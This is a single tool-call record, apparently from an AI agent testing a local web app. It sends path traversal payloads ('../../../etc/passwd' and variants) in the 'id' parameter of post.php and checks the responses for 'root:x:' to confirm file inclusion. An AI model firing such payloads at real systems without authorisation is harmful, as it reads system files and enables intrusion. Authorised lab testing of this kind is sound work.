# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"query":{"id":"{{list::row(../../../etc/passwd|../../../../etc/passwd|../../../../../etc/passwd|/etc/passwd)}}"},"regexp-match":"root:x:","url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_read_etc_passwd"}
```

